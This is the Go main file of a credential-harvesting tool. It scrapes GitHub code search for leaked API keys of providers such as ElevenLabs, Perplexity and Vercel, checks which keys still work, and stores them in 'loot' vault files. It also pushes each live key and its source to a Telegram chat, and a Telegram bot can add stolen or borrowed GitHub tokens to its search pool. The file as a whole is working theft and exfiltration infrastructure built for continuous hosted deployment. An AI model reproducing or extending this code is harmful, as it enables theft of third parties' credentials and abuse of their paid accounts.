// Command harvester runs provider harvesters, one or all of them.
//
//	harvester run      <provider>   full cycle, loops until interrupted
//	harvester dry-run  <provider>   search through regex, no verify, no writes
//	harvester status   <provider>   vault counts and token pool health
//	harvester run-all               daemon over every registered provider
//
// run-all is the deployment shape: it rotates providers forever, pushes every
// newly verified key to Telegram, and accepts GitHub tokens pasted into that
// chat without a restart.
package main

import (
	"context"
	"flag"
	"fmt"
	"os"
	"os/signal"
	"path/filepath"
	"sort"
	"strconv"
	"strings"
	"sync"
	"syscall"
	"time"

	"harvester/internal/config"
	"harvester/internal/pipeline"
	"harvester/internal/telegram"
	"harvester/internal/tokens"
	"harvester/internal/vault"
	"harvester/internal/verify"

	// Providers self-register in init().
	_ "harvester/providers/anyapi"
	_ "harvester/providers/elevenlabs"
	_ "harvester/providers/freeaiapikey"
	_ "harvester/providers/inferway"
	_ "harvester/providers/opencodezen"
	_ "harvester/providers/perplexity"
	_ "harvester/providers/render"
	_ "harvester/providers/vercelgw"
)

func main() {
	if err := run(); err != nil {
		fmt.Fprintln(os.Stderr, "error:", err)
		os.Exit(1)
	}
}

func run() error {
	if len(os.Args) < 2 {
		usage()
		return fmt.Errorf("command required")
	}
	cmd := os.Args[1]

	fs := flag.NewFlagSet(cmd, flag.ExitOnError)
	root := fs.String("root", defaultRoot(), "project root (git-key_scraper)")
	env := fs.String("tokens", "", "path to git.env (default: <root>/git_core/git.env)")
	cycles := fs.Int("cycles", 0, "number of cycles (0 = loop until interrupted)")
	interval := fs.Duration("interval", 30*time.Second, "pause between cycles")
	maxQueries := fs.Int("max-queries", 0, "cap the query matrix (0 = all)")
	only := fs.String("providers", "", "run-all: comma separated subset of providers")
	quiet := fs.Bool("quiet", false, "suppress per-stage logs")

	// flag.Parse stops at the first non-flag argument, so `dry-run elevenlabs
	// --max-queries 40` would silently ignore the flags. Parse in a loop to
	// accept flags on either side of the provider name.
	var positional []string
	args := os.Args[2:]
	for len(args) > 0 {
		if err := fs.Parse(args); err != nil {
			return err
		}
		if fs.NArg() == 0 {
			break
		}
		positional = append(positional, fs.Arg(0))
		args = fs.Args()[1:]
	}

	envPath := *env
	if envPath == "" {
		envPath = filepath.Join(*root, "git_core", "git.env")
	}

	seed(*root)

	ctx, stop := signal.NotifyContext(context.Background(), os.Interrupt, syscall.SIGTERM)
	defer stop()

	if cmd == "run-all" {
		return runAll(ctx, *root, envPath, *interval, *maxQueries, *quiet, *only)
	}

	if len(positional) < 1 {
		usage()
		return fmt.Errorf("provider required")
	}
	name := positional[0]

	newVer, ok := verify.Lookup(name)
	if !ok {
		return fmt.Errorf("unknown provider %q (registered: %v)", name, verify.Registered())
	}

	cfg, err := config.Load(filepath.Join(projectDir(), "providers", name), *root)
	if err != nil {
		return err
	}
	if cfg.Name != name {
		return fmt.Errorf("config name %q does not match directory %q", cfg.Name, name)
	}

	v, err := vault.New(
		cfg.Abs(cfg.Vault.Live),
		cfg.Abs(cfg.Vault.Dead),
		cfg.Abs(cfg.Vault.NoCredits),
		cfg.Abs(cfg.Vault.URLCache),
	)
	if err != nil {
		return err
	}

	if cmd == "status" {
		return status(cfg, v, envPath)
	}

	// Code search is 10 requests/minute per token; fetch is 5000/hour. The pool
	// applies the right interval per stage.
	toks, err := loadTokens(envPath)
	if err != nil {
		return err
	}
	pool := tokens.NewPool(toks)
	fmt.Printf("[tokens] %d loaded\n", len(toks))

	ver, err := newVer()
	if err != nil {
		return err
	}

	tg := telegram.New(os.Getenv("TELEGRAM_BOT_TOKEN"), os.Getenv("TELEGRAM_CHAT_ID"))

	p := pipeline.New(cfg, pool, v, ver, pipeline.Options{
		DryRun:     cmd == "dry-run",
		Quiet:      *quiet,
		MaxQueries: *maxQueries,
		OnLive:     liveNotifier(tg, cfg.DisplayName),
	})

	fmt.Printf("[%s] %s  (%s)\n", cmd, cfg.DisplayName, cfg.Name)

	n := 0
	for {
		if err := p.Cycle(ctx); err != nil {
			return err
		}
		fmt.Printf("\n--- cycle %d funnel ---\n%s\n", n+1, p.Ledger().Report())

		n++
		if *cycles > 0 && n >= *cycles {
			break
		}
		if ctx.Err() != nil {
			break
		}
		fmt.Printf("\nnext cycle in %s (Ctrl+C to stop)\n", *interval)
		select {
		case <-ctx.Done():
			return nil
		case <-time.After(*interval):
		}
	}

	live, dead, noCred, urls := v.Counts()
	fmt.Printf("\n[vault] live %d | dead %d | no-credits %d | urls cached %d\n",
		live, dead, noCred, urls)
	return nil
}

// runAll rotates every provider forever. This is what the Render deployment
// runs: one process, all gateways, Telegram as the sink.
func runAll(ctx context.Context, root, envPath string, interval time.Duration,
	maxQueries int, quiet bool, only string) error {

	toks, err := loadTokens(envPath)
	if err != nil {
		return err
	}
	pool := tokens.NewPool(toks)
	fmt.Printf("[tokens] %d loaded\n", len(toks))

	tg := telegram.New(os.Getenv("TELEGRAM_BOT_TOKEN"), os.Getenv("TELEGRAM_CHAT_ID"))
	sink := &tokenSink{pool: pool, file: envPath}
	state := &cycleState{started: time.Now()}

	pipes, err := buildPipelines(root, pool, tg, maxQueries, quiet, only)
	if err != nil {
		return err
	}
	if len(pipes) == 0 {
		return fmt.Errorf("no providers loaded")
	}

	if tg.Enabled() {
		go func() {
			bot := telegram.NewBot(tg, sink, botCommands(pipes, sink, state))
			if err := bot.Run(ctx); err != nil {
				fmt.Printf("[telegram] bot stopped: %v\n", err)
			}
		}()
		fmt.Printf("[telegram] bot live, chat %s\n", tg.ChatID())
		_ = tg.Send(ctx, "harvester started\n"+sink.TokenStats())
	} else {
		fmt.Println("[telegram] not configured; live keys go to the vault files only")
	}

	names := make([]string, 0, len(pipes))
	for _, p := range pipes {
		names = append(names, p.name)
	}
	fmt.Printf("[run-all] %d providers: %s\n", len(pipes), strings.Join(names, ", "))

	n := 0
	for {
		for _, p := range pipes {
			if ctx.Err() != nil {
				return nil
			}
			state.begin(n+1, p.name)
			fmt.Printf("\n=== cycle %d :: %s ===\n", n+1, p.name)
			if err := p.pipe.Cycle(ctx); err != nil {
				fmt.Printf("[%s] cycle error: %v\n", p.name, err)
				state.fail(p.name, err)
				continue
			}
			report := p.pipe.Ledger().Report()
			fmt.Println(report)
			state.finish(p.name, report)
			live, dead, noCred, urls := p.vault.Counts()
			fmt.Printf("[%s vault] live %d | dead %d | no-credits %d | urls %d\n",
				p.name, live, dead, noCred, urls)
		}
		n++
		if ctx.Err() != nil {
			return nil
		}
		fmt.Printf("\nnext round in %s (Ctrl+C to stop)\n", interval)
		select {
		case <-ctx.Done():
			return nil
		case <-time.After(interval):
		}
	}
}

// cycleState is what the bot reports about the run in progress. The pipeline
// itself keeps no history, so this is the only place a /stats reply can come
// from.
type cycleState struct {
	mu       sync.Mutex
	started  time.Time
	round    int
	provider string
	report   string
	lastErr  string
}

func (s *cycleState) begin(round int, provider string) {
	s.mu.Lock()
	defer s.mu.Unlock()
	s.round = round
	s.provider = provider
	s.report = ""
	s.lastErr = ""
}

func (s *cycleState) finish(provider, report string) {
	s.mu.Lock()
	defer s.mu.Unlock()
	s.provider = provider
	s.report = report
}

func (s *cycleState) fail(provider string, err error) {
	s.mu.Lock()
	defer s.mu.Unlock()
	s.provider = provider
	s.lastErr = err.Error()
}

func (s *cycleState) snapshot() (round int, provider, report, lastErr string, up time.Duration) {
	s.mu.Lock()
	defer s.mu.Unlock()
	return s.round, s.provider, s.report, s.lastErr, time.Since(s.started)
}

// botCommands builds the reply table. Every closure reads live state, so the
// answers stay current without the bot holding any state of its own.
func botCommands(pipes []namedPipeline, sink *tokenSink,
	state *cycleState) map[string]func() string {

	return map[string]func() string{
		"status": func() string {
			round, provider, _, lastErr, up := state.snapshot()
			var b strings.Builder
			fmt.Fprintf(&b, "harvester  up %s\nround %d  now: %s\n", up.Round(time.Second), round, provider)
			if lastErr != "" {
				fmt.Fprintf(&b, "last error: %s\n", lastErr)
			}
			var tl, td, tn, tu int
			b.WriteString("\n")
			for _, p := range pipes {
				live, dead, noCred, urls := p.vault.Counts()
				tl, td, tn, tu = tl+live, td+dead, tn+noCred, tu+urls
				fmt.Fprintf(&b, "%-13s live %d | dead %d | nocred %d | urls %d\n",
					p.name, live, dead, noCred, urls)
			}
			fmt.Fprintf(&b, "\ntotal  live %d | dead %d | nocred %d | urls %d", tl, td, tn, tu)
			return b.String()
		},

		"live": func() string {
			var b strings.Builder
			total := 0
			for _, p := range pipes {
				lines := p.vault.RecentLive(5)
				if len(lines) == 0 {
					continue
				}
				live, _, _, _ := p.vault.Counts()
				total += live
				fmt.Fprintf(&b, "\n%s (%d)\n", p.name, live)
				for _, l := range lines {
					fmt.Fprintf(&b, "  %s\n", l)
				}
			}
			if b.Len() == 0 {
				return "no live keys yet"
			}
			return fmt.Sprintf("live keys: %d\n%s", total, b.String())
		},

		"stats": func() string {
			round, provider, report, lastErr, _ := state.snapshot()
			if report == "" && lastErr == "" {
				return fmt.Sprintf("round %d: %s still running, no funnel yet", round, provider)
			}
			head := fmt.Sprintf("round %d :: %s\n", round, provider)
			if lastErr != "" {
				return head + "error: " + lastErr
			}
			return head + report
		},

		"providers": func() string {
			names := make([]string, 0, len(pipes))
			for _, p := range pipes {
				names = append(names, p.name)
			}
			return fmt.Sprintf("%d providers\n%s", len(pipes), strings.Join(names, "\n"))
		},

		"tokens": sink.TokenStats,

		"uptime": func() string {
			_, provider, _, _, up := state.snapshot()
			return fmt.Sprintf("up %s\ncurrent: %s", up.Round(time.Second), provider)
		},
	}
}

// seedDir is where Render mounts the secret files that carry a vault.
const seedDir = "/etc/secrets"

// seedPrefix is prepended to every secret file name. Render rejects a name that
// starts with a digit, and two vault files do (11lab_dead.txt, 11lab-paid.txt).
const seedPrefix = "seed_"

type seedPart struct {
	path string
	n    int
}

// seed restores vault files uploaded as Render secret files.
//
// Render mounts them at /etc/secrets/<name>, caps each at 1 MB and forbids a
// slash or a leading digit in the name. So a file is uploaded as
// "seed_<name>" and, when it is over the cap, split into "seed_<name>.1",
// "seed_<name>.2", ... which are concatenated here in numeric order. The result
// is merged into binbox/loot/<name>: the vault is append-only, so a line already
// on disk is never written twice and a key the running instance found is never
// lost.
func seed(root string) {
	ents, err := os.ReadDir(seedDir)
	if err != nil {
		return
	}
	fmt.Printf("[seed] %d files in %s\n", len(ents), seedDir)

	parts := map[string][]seedPart{}
	for _, e := range ents {
		if e.IsDir() || !strings.HasPrefix(e.Name(), seedPrefix) {
			continue
		}
		name, n := strings.TrimPrefix(e.Name(), seedPrefix), 0
		if i := strings.LastIndex(name, "."); i > 0 {
			if v, err := strconv.Atoi(name[i+1:]); err == nil {
				name, n = name[:i], v
			}
		}
		parts[name] = append(parts[name], seedPart{filepath.Join(seedDir, e.Name()), n})
	}

	for name, ps := range parts {
		sort.Slice(ps, func(i, j int) bool { return ps[i].n < ps[j].n })
		var b strings.Builder
		for _, p := range ps {
			raw, err := os.ReadFile(p.path)
			if err != nil {
				fmt.Printf("[seed] %s: %v\n", name, err)
				continue
			}
			b.Write(raw)
		}
		if b.Len() == 0 {
			continue
		}
		added := mergeVaultFile(filepath.Join(root, "binbox", "loot", name), b.String())
		fmt.Printf("[seed] %s: %d new lines\n", name, added)
	}
}

// mergeVaultFile appends the lines of body that the file does not already hold.
func mergeVaultFile(path, body string) int {
	seen := map[string]bool{}
	if raw, err := os.ReadFile(path); err == nil {
		for _, l := range strings.Split(string(raw), "\n") {
			if l = strings.TrimSpace(l); l != "" {
				seen[l] = true
			}
		}
	}

	var out []string
	for _, l := range strings.Split(body, "\n") {
		l = strings.TrimSpace(l)
		if l == "" || seen[l] {
			continue
		}
		seen[l] = true
		out = append(out, l)
	}
	if len(out) == 0 {
		return 0
	}

	if err := os.MkdirAll(filepath.Dir(path), 0o755); err != nil {
		fmt.Printf("[seed] %s: %v\n", path, err)
		return 0
	}
	f, err := os.OpenFile(path, os.O_APPEND|os.O_CREATE|os.O_WRONLY, 0o644)
	if err != nil {
		fmt.Printf("[seed] %s: %v\n", path, err)
		return 0
	}
	defer f.Close()
	if _, err := f.WriteString(strings.Join(out, "\n") + "\n"); err != nil {
		fmt.Printf("[seed] %s: %v\n", path, err)
		return 0
	}
	return len(out)
}

type namedPipeline struct {
	name  string
	pipe  *pipeline.Pipeline
	vault *vault.Vault
}

func buildPipelines(root string, pool *tokens.Pool, tg *telegram.Client,
	maxQueries int, quiet bool, only string) ([]namedPipeline, error) {

	want := map[string]bool{}
	for _, n := range strings.Split(only, ",") {
		if n = strings.TrimSpace(n); n != "" {
			want[n] = true
		}
	}

	var out []namedPipeline
	for _, name := range verify.Registered() {
		if len(want) > 0 && !want[name] {
			continue
		}
		cfg, err := config.Load(filepath.Join(projectDir(), "providers", name), root)
		if err != nil {
			fmt.Printf("[skip] %s: %v\n", name, err)
			continue
		}
		newVer, ok := verify.Lookup(name)
		if !ok {
			continue
		}
		ver, err := newVer()
		if err != nil {
			fmt.Printf("[skip] %s: %v\n", name, err)
			continue
		}
		v, err := vault.New(
			cfg.Abs(cfg.Vault.Live),
			cfg.Abs(cfg.Vault.Dead),
			cfg.Abs(cfg.Vault.NoCredits),
			cfg.Abs(cfg.Vault.URLCache),
		)
		if err != nil {
			fmt.Printf("[skip] %s: %v\n", name, err)
			continue
		}

		out = append(out, namedPipeline{
			name:  name,
			vault: v,
			pipe: pipeline.New(cfg, pool, v, ver, pipeline.Options{
				Quiet:      quiet,
				MaxQueries: maxQueries,
				OnLive:     liveNotifier(tg, cfg.DisplayName),
			}),
		})
	}
	return out, nil
}

// liveNotifier returns the OnLive hook. It runs on a verify worker, so the send
// is bounded by its own timeout and a failure never blocks the pipeline.
func liveNotifier(tg *telegram.Client, display string) func(string, string, string) {
	if tg == nil || !tg.Enabled() {
		return nil
	}
	return func(key, info, source string) {
		msg := fmt.Sprintf("🔑 %s\n%s", display, key)
		if info != "" {
			msg += "\n" + info
		}
		msg += "\nsrc: " + source

		sctx, cancel := context.WithTimeout(context.Background(), 20*time.Second)
		defer cancel()
		if err := tg.Send(sctx, msg); err != nil {
			fmt.Printf("[telegram] send failed: %v\n", err)
		}
	}
}

// tokenSink lets the Telegram bot grow the pool. New tokens are also appended
// to the token file so they survive a restart.
type tokenSink struct {
	pool *tokens.Pool
	file string
}

func (s *tokenSink) AddToken(tok string) bool {
	if !s.pool.Add(tok) {
		return false
	}
	f, err := os.OpenFile(s.file, os.O_APPEND|os.O_CREATE|os.O_WRONLY, 0o600)
	if err != nil {
		fmt.Printf("[tokens] could not persist new token: %v\n", err)
		return true
	}
	defer f.Close()
	if _, err := f.WriteString("GITHUB_TOKEN_BOT=" + tok + "\n"); err != nil {
		fmt.Printf("[tokens] could not persist new token: %v\n", err)
	}
	return true
}

func (s *tokenSink) TokenStats() string {
	alive, dead := s.pool.Stats()
	return fmt.Sprintf("token pool\nalive: %d\ndead:  %d", alive, dead)
}

// loadTokens prefers GITHUB_TOKENS from the environment, which is how the
// Render deployment supplies its pool, and falls back to the local file.
func loadTokens(envPath string) ([]string, error) {
	if raw := os.Getenv("GITHUB_TOKENS"); strings.TrimSpace(raw) != "" {
		return tokens.FromList(raw)
	}
	return tokens.Load(envPath)
}

func status(cfg *config.Config, v *vault.Vault, envPath string) error {
	live, dead, noCred, urls := v.Counts()
	liveP, deadP, noCredP, urlP := v.Paths()

	fmt.Printf("%s (%s)\n\n", cfg.DisplayName, cfg.Name)
	fmt.Printf("  live keys    %6d   %s\n", live, liveP)
	fmt.Printf("  dead keys    %6d   %s\n", dead, deadP)
	fmt.Printf("  no credits   %6d   %s\n", noCred, noCredP)
	fmt.Printf("  urls cached  %6d   %s\n", urls, urlP)

	toks, err := loadTokens(envPath)
	if err != nil {
		fmt.Printf("\n  token pool   unavailable: %v\n", err)
		return nil
	}
	fmt.Printf("\n  token pool   %6d\n", len(toks))
	return nil
}

// projectDir is the directory holding go.mod.
func projectDir() string {
	exe, err := os.Executable()
	if err == nil {
		// bin/harvester.exe -> project root
		if d := filepath.Dir(filepath.Dir(exe)); filepath.Base(d) == "harvester" {
			return d
		}
	}
	wd, _ := os.Getwd()
	if filepath.Base(wd) == "harvester" {
		return wd
	}
	return filepath.Join(wd, "harvester")
}

// defaultRoot is the parent of the harvester module (git-key_scraper).
func defaultRoot() string {
	if r := os.Getenv("HARVESTER_ROOT"); r != "" {
		return r
	}
	return filepath.Dir(projectDir())
}

func usage() {
	fmt.Println("usage: harvester <run|dry-run|status> <provider> [flags]")
	fmt.Println("       harvester run-all [flags]")
	fmt.Println()
	fmt.Println("commands:")
	fmt.Println("  run       full cycle: search, scrape, verify, write vaults")
	fmt.Println("  dry-run   search through regex only; no verify, no vault writes")
	fmt.Println("  status    vault counts and token pool")
	fmt.Println("  run-all   daemon over every registered provider")
	fmt.Println()
	fmt.Println("env:")
	fmt.Println("  GITHUB_TOKENS       comma/space/newline separated token pool")
	fmt.Println("  TELEGRAM_BOT_TOKEN  bot token for live keys and token intake")
	fmt.Println("  TELEGRAM_CHAT_ID    the only chat allowed to feed tokens")
	fmt.Println("  HARVESTER_ROOT      project root override")
	fmt.Println()
	fmt.Printf("providers: %v\n", verify.Registered())
}
